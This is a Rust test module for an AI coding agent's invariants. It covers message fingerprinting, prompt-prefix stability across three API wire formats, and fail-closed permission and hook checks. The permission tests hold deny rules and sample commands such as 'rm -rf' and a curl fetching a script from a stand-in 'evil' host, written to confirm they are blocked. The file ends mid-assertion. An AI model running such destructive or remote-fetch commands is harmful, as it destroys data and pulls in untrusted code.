//! Formal Invariant Bounded Model-Checking Proof Suite (Core Invariants 1..10).
//!
//! Deterministic `SplitMix64` bounded exhaustive & differential model checks proving
//! zero counterexamples across all 10 Core Invariant families of `apex-v14a`.
//! Compiled strictly under `#[cfg(test)]`.
#![cfg(test)]
#![allow(clippy::disallowed_methods)]

use std::collections::{BTreeMap, BTreeSet};
use std::fs::{self, OpenOptions};
use std::io::{Read as _, Write as _};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant, UNIX_EPOCH};

use serde_json::{json, value::RawValue};

use crate::agent::TurnUsage;
use crate::batch::{classify_parallel_bash, keys_conflict, schedule_waves, ResourceKey, ToolRoundCtx};
use crate::client::anthropic::tests::serialize_with_prefix_for_test;
use crate::client::responses::tests::serialize_for_test as resp_serialize_for_test;
use crate::client::tests::{
    parse_complete_for_test, serialize_chat_for_test, set_wire_api, spawn_recording_once,
    wire_prefix_roundtrip,
};
use crate::client::{ChatClient, StreamDelta, WirePrefix};
use crate::compaction::tests::{apply_stale_for_test, plan_has_prune, plan_stale_for_test};
use crate::compaction::{
    fold_core, is_obs_prune_stub, obs_prune_min_total, rent_or_buy_savings_with_horizon,
    tier2_tail_start, CompactionCtx, EpochController, EPOCH_KEEP_MIN_TOKENS, MILESTONE_PREFIX,
    OBS_PRUNE_CLIFF_COOLDOWN_TURNS, OBS_PRUNE_KEEP_MIN_TOKENS, OBS_PRUNE_KEEP_TURNS,
};
use crate::config::{ApprovalMode, ReasoningEffort, Settings};
use crate::execution::{
    run_process, short_seconds, CaptureSpec, IdleWatch, ProcessRequest, SpamChunker, SpamWatch,
    StdinMode, Termination, SPAM_CHUNK_BYTES,
};
use crate::hooks::{Hooks, PreToolResult, MAX_HOOKS_PER_EVENT};
use crate::notes::{self, ChangeWatch, ClosingCheck};
use crate::permissions::{PermissionDecision, Permissions, TurnPermissions};
use crate::providers::{ActiveEndpoint, CompatFlags, Prices, WireApi};
use crate::registry::Registry;
use crate::sessions::{self, CompactionRecord, TokenUsage};
use crate::state::{CancelToken, Core};
use crate::tools::{
    edit_file, evaluate_permissions, pre_tool_use_checked, read_file_for_test, write_file,
    OutputCaps, ReadCache, UNCHANGED_READ_PREFIX,
};
use crate::types::{ChatMessage, Image, ToolCall, ToolCallFunction};
use crate::worker::{self, PySlot, WorkerKind};

// ---------------------------------------------------------------------------
// Deterministic SplitMix64 PRNG & RAII helpers
// ---------------------------------------------------------------------------

#[derive(Clone, Debug)]
struct SplitMix64(u64);

impl SplitMix64 {
    fn new(seed: u64) -> Self {
        Self(seed)
    }
    fn next_u64(&mut self) -> u64 {
        self.0 = self.0.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    }
    fn range(&mut self, lo: usize, hi: usize) -> usize {
        debug_assert!(lo < hi);
        lo + (self.next_u64() as usize % (hi - lo))
    }
    fn bool(&mut self) -> bool {
        (self.next_u64() & 1) == 1
    }
    fn pick<'a, T>(&mut self, xs: &'a [T]) -> &'a T {
        &xs[self.range(0, xs.len())]
    }
    fn ascii(&mut self, lo: usize, hi: usize) -> String {
        const A: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-/.";
        let n = self.range(lo, hi);
        (0..n).map(|_| *self.pick(A) as char).collect()
    }
    fn bytes(&mut self, len: usize) -> Vec<u8> {
        let mut out = Vec::with_capacity(len);
        while out.len() < len {
            let v = self.next_u64().to_le_bytes();
            let take = (len - out.len()).min(8);
            out.extend_from_slice(&v[..take]);
        }
        out
    }
}

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let p = std::env::temp_dir().join(format!("omx-proof-{tag}-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&p).expect("create proof tempdir");
        Self(p)
    }
    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = fs::set_permissions(&self.0, fs::Permissions::from_mode(0o755));
        }
        let _ = fs::remove_dir_all(&self.0);
    }
}

#[cfg(unix)]
struct ModeGuard {
    path: PathBuf,
    restore: u32,
}

#[cfg(unix)]
impl ModeGuard {
    fn set(path: &Path, mode: u32, restore: u32) -> Self {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(path, fs::Permissions::from_mode(mode)).unwrap();
        Self {
            path: path.to_path_buf(),
            restore,
        }
    }
}

#[cfg(unix)]
impl Drop for ModeGuard {
    fn drop(&mut self) {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&self.path, fs::Permissions::from_mode(self.restore));
    }
}

fn make_tool_call(id: &str, name: &str, args: &str) -> ToolCall {
    ToolCall {
        id: id.into(),
        kind: "function".into(),
        function: ToolCallFunction {
            name: name.into(),
            arguments: args.into(),
        },
        extra_content: None,
    }
}

fn tool_exchange(id: &str, tool: &str, args: &str, out: &str) -> [ChatMessage; 2] {
    [
        ChatMessage::assistant(None, Some(vec![make_tool_call(id, tool, args)])),
        ChatMessage::tool(id, out),
    ]
}

fn spawn_sse_server(responses: Vec<String>) -> (String, std::sync::mpsc::Receiver<Vec<u8>>) {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        for resp in responses {
            let Ok((mut s, _)) = listener.accept() else {
                return;
            };
            let (mut hdr, mut b) = (Vec::new(), [0u8; 1]);
            while !hdr.ends_with(b"\r\n\r\n") {
                if s.read(&mut b).unwrap_or(0) != 1 {
                    return;
                }
                hdr.push(b[0]);
            }
            let cl: usize = String::from_utf8_lossy(&hdr)
                .lines()
                .find_map(|l| {
                    let (k, v) = l.split_once(':')?;
                    k.eq_ignore_ascii_case("content-length")
                        .then(|| v.trim().parse().ok())?
                })
                .unwrap_or(0);
            let mut body = vec![0u8; cl];
            if cl > 0 && s.read_exact(&mut body).is_err() {
                return;
            }
            let _ = tx.send(body);
            let _ = s.write_all(resp.as_bytes());
            let _ = s.flush();
        }
    });
    (format!("http://{addr}/v1"), rx)
}

fn extract_json_array_inner(body: &[u8], key: &str) -> Vec<u8> {
    let needle = format!("\"{key}\":[");
    let pos = body
        .windows(needle.len())
        .position(|w| w == needle.as_bytes())
        .unwrap_or_else(|| panic!("missing key {key} in {}", String::from_utf8_lossy(body)));
    let start = pos + needle.len();
    let (mut depth, mut in_str, mut esc) = (1usize, false, false);
    for (i, &b) in body[start..].iter().enumerate() {
        if in_str {
            if esc {
                esc = false;
            } else if b == b'\\' {
                esc = true;
            } else if b == b'"' {
                in_str = false;
            }
            continue;
        }
        match b {
            b'"' => in_str = true,
            b'[' => depth += 1,
            b']' => {
                depth -= 1;
                if depth == 0 {
                    return body[start..start + i].to_vec();
                }
            }
            _ => {}
        }
    }
    panic!("unclosed array for key {key}");
}

// ---------------------------------------------------------------------------
// PROOF 1: KV-Prefix Immutability & Wire Fingerprint (Inv 1)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv1_kv_prefix_immutability_and_wire_fp() {
    let mut rng = SplitMix64::new(0x1001_a1b2_c3d4_e5f6);

    // 1A. Exhaustive full-byte sensitivity of `hash_bytes` through `ChatMessage::wire_fp()`.
    // Tests every single tail/chunk/32B/64B-stripe boundary length and every byte offset.
    for len in [
        1usize, 2, 3, 4, 5, 7, 8, 9, 15, 16, 17, 31, 32, 33, 63, 64, 65, 95, 96, 127, 128, 129,
        192, 256, 257, 300, 513,
    ] {
        let base: String = (0..len)
            .map(|i| (b'a' + ((i * 7 + len * 3) % 26) as u8) as char)
            .collect();
        let m0 = ChatMessage::user(base.clone());
        let fp0 = m0.wire_fp();
        assert_ne!(fp0, 0, "wire_fp must never be 0");
        assert_eq!(fp0, m0.wire_fp(), "wire_fp must be deterministic");
        let bytes = base.as_bytes();
        for pos in 0..len {
            let mut mutated = bytes.to_vec();
            mutated[pos] ^= 0x01; // flip lowest bit (stays valid ASCII/UTF-8: 'a'..='z' <-> '`'..='{')
            let m1 = ChatMessage::user(String::from_utf8(mutated).unwrap());
            let fp1 = m1.wire_fp();
            assert_ne!(
                fp0, fp1,
                "INV1 counterexample: wire_fp blind to 1-bit flip at offset {pos}/{len}"
            );
        }
    }

    // Stripe-order permutation sensitivity (8B and 16B lanes inside 64B and 128B payloads).
    for total in [64usize, 128] {
        let base: Vec<u8> = (0..total).map(|i| b'A' + ((i % 26) as u8)).collect();
        let fp_base = ChatMessage::user(String::from_utf8(base.clone()).unwrap()).wire_fp();
        for lane in [8usize, 16] {
            for a in (0..total).step_by(lane) {
                for b in (a + lane..total).step_by(lane) {
                    if base[a..a + lane] == base[b..b + lane] {
                        continue;
                    }
                    let mut swapped = base.clone();
                    for k in 0..lane {
                        swapped.swap(a + k, b + k);
                    }
                    let fp_sw =
                        ChatMessage::user(String::from_utf8(swapped).unwrap()).wire_fp();
                    assert_ne!(
                        fp_base, fp_sw,
                        "INV1 counterexample: wire_fp invariant under {lane}B lane swap ({a}, {b}) in {total}B"
                    );
                }
            }
        }
    }

    // Every wire-visible ChatMessage field changes wire_fp().
    let base_msg = ChatMessage {
        role: "assistant".into(),
        content: Some("hello".into()),
        tool_calls: Some(vec![make_tool_call("c1", "read_file", r#"{"path":"a.rs"}"#)]),
        tool_call_id: Some("id1".into()),
        reasoning_content: Some("rc".into()),
        reasoning: Some("r".into()),
        reasoning_details: Some(RawValue::from_string(r#"[{"type":"reasoning.text","text":"rc"}]"#.into()).unwrap()),
        reasoning_origin: Some("origA".into()),
        images: Some(vec![Image {
            mime: "image/png".into(),
            data: "AAAA".into(),
            width: 10,
            height: 20,
            label: Some("img".into()),
        }]),
        ..ChatMessage::default()
    };
    let fp_all = base_msg.wire_fp();
    type MsgMutation = (&'static str, fn(&mut ChatMessage));
    let mutations: [MsgMutation; 11] = [
        ("role", |m| m.role = "user".into()),
        ("content", |m| m.content = Some("hellp".into())),
        ("tool_call_id", |m| m.tool_call_id = Some("id2".into())),
        ("reasoning_origin", |m| m.reasoning_origin = Some("origB".into())),
        ("reasoning_content", |m| m.reasoning_content = Some("rd".into())),
        ("reasoning", |m| m.reasoning = Some("s".into())),
        ("reasoning_details", |m| {
            m.reasoning_details = Some(
                RawValue::from_string(r#"[{"type":"reasoning.text","text":"rd"}]"#.into()).unwrap(),
            );
        }),
        ("tool_call.arguments", |m| {
            m.tool_calls.as_mut().unwrap()[0].function.arguments = r#"{"path":"b.rs"}"#.into();
        }),
        ("image.data", |m| m.images.as_mut().unwrap()[0].data = "AAAB".into()),
        ("image.dims", |m| m.images.as_mut().unwrap()[0].width = 11),
        ("image.label", |m| m.images.as_mut().unwrap()[0].label = Some("img2".into())),
    ];
    for (field, mutate) in mutations {
        let mut m = base_msg.clone();
        mutate(&mut m);
        assert_ne!(
            m.wire_fp(),
            fp_all,
            "INV1 counterexample: mutating {field} did not change wire_fp"
        );
    }

    // 1B. Bounded model check of `narrate_approval_policy`: NEVER mutates or inserts before `sent_len`
    // (or before `persisted_count` when already saved).
    let td = TempDir::new("inv1-narrate");
    let (core, _rx) = Core::new(td.path().to_path_buf()).unwrap();
    let modes = [ApprovalMode::Auto, ApprovalMode::Ask, ApprovalMode::Readonly];
    for trial in 0..80 {
        let sid = sessions::create(&core, td.path().display().to_string())
            .unwrap()
            .id;
        let len = rng.range(2, 11);
        let mut msgs = vec![ChatMessage::system("sys prompt")];
        for i in 1..len {
            if i == len - 1 {
                if rng.bool() {
                    msgs.push(ChatMessage::user(format!("u-{trial}-{i}")));
                } else {
                    msgs.push(ChatMessage::tool(format!("tc-{i}"), format!("out-{i}")));
                }
            } else {
                match i % 3 {
                    1 => msgs.push(ChatMessage::user(format!("u-{trial}-{i}"))),
                    2 => msgs.push(ChatMessage::assistant(
                        Some(format!("a-{trial}-{i}")),
                        Some(vec![make_tool_call(&format!("tc-{i}"), "read_file", r#"{"path":"x"}"#)]),
                    )),
                    _ => msgs.push(ChatMessage::tool(format!("tc-{}", i - 1), format!("res-{i}"))),
                }
            }
        }
        let sent_len = rng.range(0, msgs.len() + 1);
        let saved = rng.bool();
        {
            let mut map = core.sessions.lock().await;
            let d = map.entry(sid.clone()).or_default();
            d.persisted_count = if saved { msgs.len() } else { 0 };
            d.reported_approval_mode = if rng.bool() {
                Some(*rng.pick(&modes))
            } else {
                None
            };
        }
        let target_mode = *rng.pick(&modes);
        let frozen_prefix_len = if saved { msgs.len() } else { sent_len };
        let before_fps: Vec<u64> = msgs[..frozen_prefix_len]
            .iter()
            .map(ChatMessage::wire_fp)
            .collect();
        let before_json: Vec<String> = msgs[..frozen_prefix_len]
            .iter()
            .map(|m| serde_json::to_string(m).unwrap())
            .collect();

        notes::narrate_approval_policy(&core, &sid, target_mode, &mut msgs, sent_len).await;

        assert!(
            msgs.len() >= frozen_prefix_len,
            "trial {trial}: narrate_approval_policy shrunk history below frozen prefix"
        );
        for i in 0..frozen_prefix_len {
            assert_eq!(
                msgs[i].wire_fp(),
                before_fps[i],
                "INV1 counterexample: trial {trial} narrate_approval_policy mutated frozen msg[{i}] (sent_len={sent_len}, saved={saved})"
            );
            assert_eq!(
                serde_json::to_string(&msgs[i]).unwrap(),
                before_json[i],
                "INV1 counterexample: trial {trial} wire bytes changed at frozen msg[{i}]"
            );
        }
    }

    // 1C. `WirePrefix` + `clean_prefix_len` + Chat / Responses / Anthropic wire prefix invariance.
    for trial in 0..25 {
        let mut msgs = vec![
            ChatMessage::system(format!("system rules {trial}")),
            ChatMessage::user(format!("initial user prompt {trial} {}", rng.ascii(8, 32))),
        ];
        // Direct WirePrefix soundness: clean_prefix_len trusts [..trusted], verifies [trusted..n],
        // and clean_prefix_len=0 MUST catch any mutation anywhere in [0..n].
        let mut wp = WirePrefix::default();
        let start0 = wp.prepare_with_clean_prefix("orig", 1, &msgs, &[], 0);
        assert_eq!(start0, 0);
        wp.fps = msgs.iter().map(ChatMessage::wire_fp).collect();
        let mut grown = msgs.clone();
        grown.push(ChatMessage::assistant(Some("resp 0".into()), None));
        grown.push(ChatMessage::user("follow-up 1"));
        assert_eq!(
            wp.prepare_with_clean_prefix("orig", 1, &grown, &[], 2),
            2,
            "clean_prefix_len=n must hit full prefix"
        );
        assert_eq!(
            wp.prepare_with_clean_prefix("orig", 1, &grown, &[], 1),
            2,
            "partial clean_prefix_len must hit full prefix"
        );
        // Mutating ANY element in [0..n] with clean_prefix_len=0 MUST invalidate!
        for mut_idx in 0..2 {
            let mut mutated = grown.clone();
            mutated[mut_idx].content = Some(format!("tampered-{mut_idx}"));
            let (_, hit, s1) = wire_prefix_roundtrip("orig", 1, &msgs, &mutated);
            assert!(
                !hit && s1 == 0,
                "INV1 counterexample: WirePrefix missed mutation at idx {mut_idx}"
            );
        }
        // Origin / flags / effort-change mismatch MUST invalidate!
        let mut wp2 = WirePrefix {
            key: ("orig".into(), 1),
            changes: vec![],
            fps: msgs.iter().map(ChatMessage::wire_fp).collect(),
            head: vec![],
            bytes: vec![],
        };
        assert_eq!(wp2.prepare_with_clean_prefix("other-orig", 1, &grown, &[], 2), 0);
        wp2.key = ("orig".into(), 1);
        wp2.fps = msgs.iter().map(ChatMessage::wire_fp).collect();
        assert_eq!(wp2.prepare_with_clean_prefix("orig", 2, &grown, &[], 2), 0);
        wp2.key = ("orig".into(), 1);
        wp2.fps = msgs.iter().map(ChatMessage::wire_fp).collect();
        assert_eq!(
            wp2.prepare_with_clean_prefix("orig", 1, &grown, &[(1, ReasoningEffort::High)], 2),
            0
        );

        // Multi-turn wire prefix invariance across Chat, Responses, and Anthropic!
        let tools_wire = r#"[{"type":"function","function":{"name":"read_file","parameters":{"type":"object"}}}]"#;
        let mut warm_chat = ChatClient::new(
            "https://api.openai.com/v1".into(),
            Some("k".into()),
            "gpt-5".into(),
            None,
            4096,
        );
        set_wire_api(&mut warm_chat, WireApi::ChatCompletions);

        let mut warm_resp = ChatClient::new(
            "https://api.openai.com/v1".into(),
            Some("k".into()),
            "gpt-5".into(),
            None,
            4096,
        );
        set_wire_api(&mut warm_resp, WireApi::Responses);

        let mut warm_anth = ChatClient::new(
            "https://api.anthropic.com/v1".into(),
            Some("k".into()),
            "claude-opus-4-6".into(),
            None,
            4096,
        );
        set_wire_api(&mut warm_anth, WireApi::Anthropic);

        let mut prev_chat_arr: Option<Vec<u8>> = None;
        let mut prev_resp_arr: Option<Vec<u8>> = None;
        for turn in 0..4 {
            let cold_chat = ChatClient::new(
                "https://api.openai.com/v1".into(),
                Some("k".into()),
                "gpt-5".into(),
                None,
                4096,
            );
            let mut cold_resp = ChatClient::new(
                "https://api.openai.com/v1".into(),
                Some("k".into()),
                "gpt-5".into(),
                None,
                4096,
            );
            set_wire_api(&mut cold_resp, WireApi::Responses);
            let mut cold_anth = ChatClient::new(
                "https://api.anthropic.com/v1".into(),
                Some("k".into()),
                "claude-opus-4-6".into(),
                None,
                4096,
            );
            set_wire_api(&mut cold_anth, WireApi::Anthropic);

            let chat_w = serialize_chat_for_test(&warm_chat, &msgs, 1024, tools_wire).unwrap();
            let chat_c = serialize_chat_for_test(&cold_chat, &msgs, 1024, tools_wire).unwrap();
            assert_eq!(chat_w, chat_c, "Chat warm != cold at trial {trial} turn {turn}");

            let resp_w = resp_serialize_for_test(&warm_resp, &msgs, 1024, tools_wire).unwrap();
            let resp_c = resp_serialize_for_test(&cold_resp, &msgs, 1024, tools_wire).unwrap();
            assert_eq!(resp_w, resp_c, "Responses warm != cold at trial {trial} turn {turn}");

            let (anth_w, anth_pw, _) =
                serialize_with_prefix_for_test(&warm_anth, &msgs, 1024, tools_wire).unwrap();
            let (anth_c, anth_pc, _) =
                serialize_with_prefix_for_test(&cold_anth, &msgs, 1024, tools_wire).unwrap();
            assert_eq!(anth_w, anth_c, "Anthropic warm != cold at trial {trial} turn {turn}");
            assert_eq!(anth_pw, anth_pc, "Anthropic prefix warm != cold");

            // Exact prefix monotonicity on Chat ("messages") and Responses ("input"):
            let cur_chat_arr = extract_json_array_inner(&chat_w, "messages");
            if let Some(prev) = &prev_chat_arr {
                assert!(
                    cur_chat_arr.starts_with(prev) && cur_chat_arr.get(prev.len()) == Some(&b','),
                    "INV1 counterexample: Chat messages wire prefix broke at trial {trial} turn {turn}"
                );
            }
            prev_chat_arr = Some(cur_chat_arr);

            let cur_resp_arr = extract_json_array_inner(&resp_w, "input");
            if let Some(prev) = &prev_resp_arr {
                assert!(
                    cur_resp_arr.starts_with(prev) && cur_resp_arr.get(prev.len()) == Some(&b','),
                    "INV1 counterexample: Responses input wire prefix broke at trial {trial} turn {turn}"
                );
            }
            prev_resp_arr = Some(cur_resp_arr);

            // Append a new tool/assistant/user exchange for turn+1.
            let cid = format!("c_{trial}_{turn}");
            if rng.bool() {
                msgs.extend(tool_exchange(
                    &cid,
                    "read_file",
                    &format!(r#"{{"path":"src/f_{turn}.rs"}}"#),
                    &format!("content {turn} {}", rng.ascii(10, 40)),
                ));
            } else {
                msgs.push(ChatMessage::assistant(
                    Some(format!("reply {turn} {}", rng.ascii(5, 25))),
                    None,
                ));
                msgs.push(ChatMessage::user(format!("next {turn} {}", rng.ascii(5, 25))));
            }
        }
    }

    // 1D. End-to-end `stream_chat_with_clean_prefix` byte-identical parity with cold build across
    // all 3 WireApi protocols (Chat, Responses, Anthropic).
    for (wire, model, sse_ok) in [
        (
            WireApi::ChatCompletions,
            "gpt-5",
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\ndata: {\"choices\":[{\"delta\":{\"content\":\"ok\"},\"finish_reason\":\"stop\"}]}\n\ndata: [DONE]\n\n",
        ),
        (
            WireApi::Responses,
            "gpt-5",
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\ndata: {\"type\":\"response.completed\",\"response\":{\"status\":\"completed\",\"output\":[{\"type\":\"message\",\"content\":[{\"type\":\"output_text\",\"text\":\"ok\"}]}]}}\n\n",
        ),
        (
            WireApi::Anthropic,
            "claude-opus-4-6",
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\ndata: {\"type\":\"message_start\",\"message\":{\"id\":\"m1\",\"type\":\"message\",\"role\":\"assistant\",\"content\":[],\"usage\":{\"input_tokens\":5,\"output_tokens\":0}}}\n\ndata: {\"type\":\"message_delta\",\"delta\":{\"stop_reason\":\"end_turn\"},\"usage\":{\"output_tokens\":1}}\n\ndata: {\"type\":\"message_stop\"}\n\n",
        ),
    ] {
        let (url, rx) = spawn_sse_server(vec![sse_ok.into(), sse_ok.into(), sse_ok.into()]);
        let mut warm = ChatClient::new(url.clone(), None, model.into(), None, 4096);
        set_wire_api(&mut warm, wire);
        let mut cold = ChatClient::new(url, None, model.into(), None, 4096);
        set_wire_api(&mut cold, wire);

        let mut msgs = vec![ChatMessage::system("sys"), ChatMessage::user("turn 0")];
        let cancel = Arc::new(CancelToken::default());
        warm.stream_chat_with_clean_prefix(&msgs, 256, "[]", 0, cancel.clone(), |_| {})
            .await
            .unwrap();
        let _body0 = rx.recv().unwrap();

        msgs.push(ChatMessage::assistant(Some("ans 0".into()), None));
        msgs.push(ChatMessage::user("turn 1"));
        warm.stream_chat_with_clean_prefix(&msgs, 256, "[]", 2, cancel.clone(), |_| {})
            .await
            .unwrap();
        let body_warm = rx.recv().unwrap();
        cold.stream_chat_with_clean_prefix(&msgs, 256, "[]", 0, cancel, |_| {})
            .await
            .unwrap();
        let body_cold = rx.recv().unwrap();
        assert_eq!(
            body_warm, body_cold,
            "INV1 counterexample: stream_chat_with_clean_prefix diverged from cold build on {wire:?}"
        );
    }
}

// ---------------------------------------------------------------------------
// PROOF 2: Permissions & Hooks Fail-Closed Dominance (Inv 2)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv2_permissions_and_hooks_fail_closed_dominance() {
    let mut rng = SplitMix64::new(0x2002_dead_beef_cafe);
    let td = TempDir::new("inv2-perms-hooks");
    let proj = td.path().join("proj");
    let data = td.path().join("data");
    let ext_secret = td.path().join("SecretVault");
    fs::create_dir_all(proj.join(".openmax/hooks")).unwrap();
    fs::create_dir_all(data.join("hooks")).unwrap();
    fs::create_dir_all(&ext_secret).unwrap();
    fs::write(ext_secret.join("Key.TXT"), "secret\n").unwrap();
    fs::write(proj.join("safe.txt"), "hello\n").unwrap();

    // Write project permissions covering CE-2A, Critical #1, CE-2D, and High #7.
    let perm_toml = r#"
[[rules]]
effect = "deny"
tool = "bash"
arg_regex = "rm\\s+-rf|curl\\s+evil"

[[rules]]
effect = "ask"
tool = "bash"
arg_regex = "git\\s+push"

[[rules]]
effect = "deny"
tool = "write_file"
arg_regex = "protected\\.txt"

[[rules]]
effect = "allow"
tool = "edit_file"
arg_regex = "protected\\.txt"

[[rules]]
effect = "deny"
tools = ["read_file", "write_file", "edit_file", "list_dir", "glob", "grep"]
arg_regex = "secretvault"
"#;
    fs::write(proj.join(".openmax/permissions.toml"), perm_toml).unwrap();
    let perms = TurnPermissions::new(Permissions::discover(&proj, &data));

    // 2A. Differential oracle over random bash({"command": "", "commands": [...]}) batches (CE-2A).
    let safe_cmds = ["echo ok", "ls -la", "pwd", "cat safe.txt", "true"];
    let ask_cmds = ["git push origin main", "git push --tags"];
    let deny_cmds = ["rm -rf /tmp/x", "curl evil.example.com/p.sh"];
    for trial in 0..80 {
        let n = rng.range(1, 7);
        let mut cmds = Vec::with_capacity(n);
        let mut expected_rank = 1u8; // Default
        for _ in 0..n {
            match rng.range(0, 6) {
                0 => {
                    cmds.push((*rng.pick(&deny_cmds)).to_string());
                    expected_rank = expected_rank.max(3);
                }
                1 => {
                    cmds.push((*rng.pick(&ask_cmds)).to_string());
                    expected_rank = expected_rank.max(2);
                }
                _ => cmds.push((*rng.pick(&safe_cmds)).to_string()),
            }
        }
        let args = if rng.bool() {
            json!({"command": "", "commands": cmds})
        } else {
            json!({"commands": cmds})
        };
        let dec = evaluate_permissions(&perms, "bash", &args);
        let actual_rank = match dec {
            PermissionDecision::Deny { .. } => 3,
            PermissionDecision::Ask => 2,
            PermissionDecision::Default => 1,
            PermissionDecision::Allow => 0,
        };
        assert_eq!(
            actual_rank, expected_rank,
            "INV2 CE-2A counterexample at trial {trial}: args={args} got {dec:?}"
        );
    }

    // CE-2A also holds for pre_tool_use_checked declarative hook on bash!
    fs::write(
        proj.join(".openmax/hooks/block_rm.toml"),
        "event = \"pre_tool_use\"\ntool = \"bash\"\ndeny = \"rm -rf forbidden\"\n[match]\nfield = \"args.command\"\nregex = \"rm\\\\s+-rf\"\n",
    )
    .unwrap();
    let hooks_ce2a = Hooks::discover_for_mode(&proj, &data, ApprovalMode::Auto);
    assert!(
        hooks_ce2a.fail_closed_reason().is_none(),
        "block_rm.toml must parse cleanly: {:?}",
        hooks_ce2a.fail_closed_reason()
    );
    let cancel = Arc::new(CancelToken::default());
    let res = pre_tool_use_checked(
        &hooks_ce2a,
        "s1",
        "bash",
        &json!({"command": "", "commands": ["echo hi", "rm -rf /"]}),
        &proj,
        &cancel,
    )
    .await;
    assert!(
        matches!(res, PreToolResult::Block { .. }),
        "INV2 CE-2A counterexample: pre_tool_use_checked missed denied command in commands[]: {res:?}"
    );
    fs::remove_file(proj.join(".openmax/hooks/block_rm.toml")).unwrap();

    // 2B. Critical #1: edit_file creating a file via edits[] with old_string="" or content
    // MUST trigger write_file deny even when edit_file itself has an explicit allow rule!
    for args in [
        json!({"path": "protected.txt", "old_string": "", "new_string": "created"}),
        json!({"path": "protected.txt", "edits": [{"old_string": "", "new_string": "created"}]}),
        json!({"path": "protected.txt", "content": "created"}),
        json!({"files": [{"path": "safe.txt", "old_string": "hello", "new_string": "hi"}, {"path": "protected.txt", "edits": [{"old_string": "", "new_string": "boom"}]}]}),
    ] {
        let dec = evaluate_permissions(&perms, "edit_file", &args);
        assert!(
            matches!(dec, PermissionDecision::Deny { .. }),
            "INV2 Critical #1 counterexample: edit_file creation bypassed write_file deny: {args} -> {dec:?}"
        );
    }
    // Non-creating edit on protected.txt (non-empty old_string) still honors edit_file allow.
    let normal_edit = evaluate_permissions(
        &perms,
        "edit_file",
        &json!({"path": "protected.txt", "edits": [{"old_string": "a", "new_string": "b"}]}),
    );
    assert_eq!(normal_edit, PermissionDecision::Allow);

    // 2C. CE-2D: Mixed-case external paths + external symlinks blocked across read_file/list_dir/glob/grep/write_file/edit_file.
    let mixed_path = ext_secret.join("Key.TXT").to_string_lossy().into_owned();
    let mixed_dir = ext_secret.to_string_lossy().into_owned();
    for (tool, args) in [
        ("read_file", json!({"path": mixed_path})),
        ("write_file", json!({"path": mixed_path, "content": "x"})),
        ("edit_file", json!({"path": mixed_path, "old_string": "a", "new_string": "b"})),
        ("list_dir", json!({"path": mixed_dir})),
        ("glob", json!({"path": mixed_dir, "pattern": "*"})),
        ("grep", json!({"path": mixed_dir, "pattern": "secret"})),
    ] {
        assert!(
            matches!(evaluate_permissions(&perms, tool, &args), PermissionDecision::Deny { .. }),
            "INV2 CE-2D counterexample: mixed-case external path bypassed deny for {tool}"
        );
    }
    #[cfg(unix)]
    {
        let alias = td.path().join("innocent_link");
        std::os::unix::fs::symlink(&ext_secret, &alias).unwrap();
        let astr = alias.to_string_lossy().into_owned();
        for (tool, args) in [
            ("list_dir", json!({"path": astr})),
            ("glob", json!({"path": astr, "pattern": "*"})),
            ("read_file", json!({"path": alias.join("Key.TXT").to_string_lossy().into_owned()})),
        ] {
            assert!(
                matches!(evaluate_permissions(&perms, tool, &args), PermissionDecision::Deny { .. }),
                "INV2 CE-2D counterexample: symlink to denied external dir bypassed {tool}"
            );
        }
    }

    // 2D. High #7: `py` vs `bash` tier precedence matrix (project tier 0 vs global tier 1).
    let tier_cases: [(&str, &str, bool); 4] = [
        // (project rules, global rules, expect_deny)
        // Project denies bash, global tries to allow py -> project tier wins -> DENY!
        (
            "[[rules]]\neffect = \"deny\"\ntool = \"bash\"\n",
            "[[rules]]\neffect = \"allow\"\ntool = \"py\"\n",
            true,
        ),
        // Project denies bash + wildcard allow in project -> NOT explicit py -> DENY!
        (
            "[[rules]]\neffect = \"deny\"\ntool = \"bash\"\n[[rules]]\neffect = \"allow\"\ntool = \"*\"\n",
            "",
            true,
        ),
        // Global denies bash, project explicitly allows py -> higher-priority project tier wins -> ALLOW!
        (
            "[[rules]]\neffect = \"allow\"\ntool = \"py\"\n",
            "[[rules]]\neffect = \"deny\"\ntool = \"bash\"\n",
            false,
        ),
        // Project denies bash + same-tier explicit py allow -> explicit py override at same tier -> ALLOW!
        (
            "[[rules]]\neffect = \"deny\"\ntool = \"bash\"\n[[rules]]\neffect = \"allow\"\ntool = \"py\"\n",
            "",
            false,
        ),
    ];
    for (idx, (p_toml, g_toml, expect_deny)) in tier_cases.iter().enumerate() {
        let tsub = TempDir::new(&format!("inv2-tier-{idx}"));
        let (pr, dd) = (tsub.path().join("p"), tsub.path().join("d"));
        fs::create_dir_all(pr.join(".openmax")).unwrap();
        fs::create_dir_all(&dd).unwrap();
        if !p_toml.is_empty() {
            fs::write(pr.join(".openmax/permissions.toml"), p_toml).unwrap();
        }
        if !g_toml.is_empty() {
            fs::write(dd.join("permissions.toml"), g_toml).unwrap();
        }
        let tp = TurnPermissions::new(Permissions::discover_for_mode(&pr, &dd, ApprovalMode::Auto));
        let dec = evaluate_permissions(&tp, "py", &json!({"code": "1 + 1"}));
        assert_eq!(
            matches!(dec, PermissionDecision::Deny { .. }),
            *expect_deny,
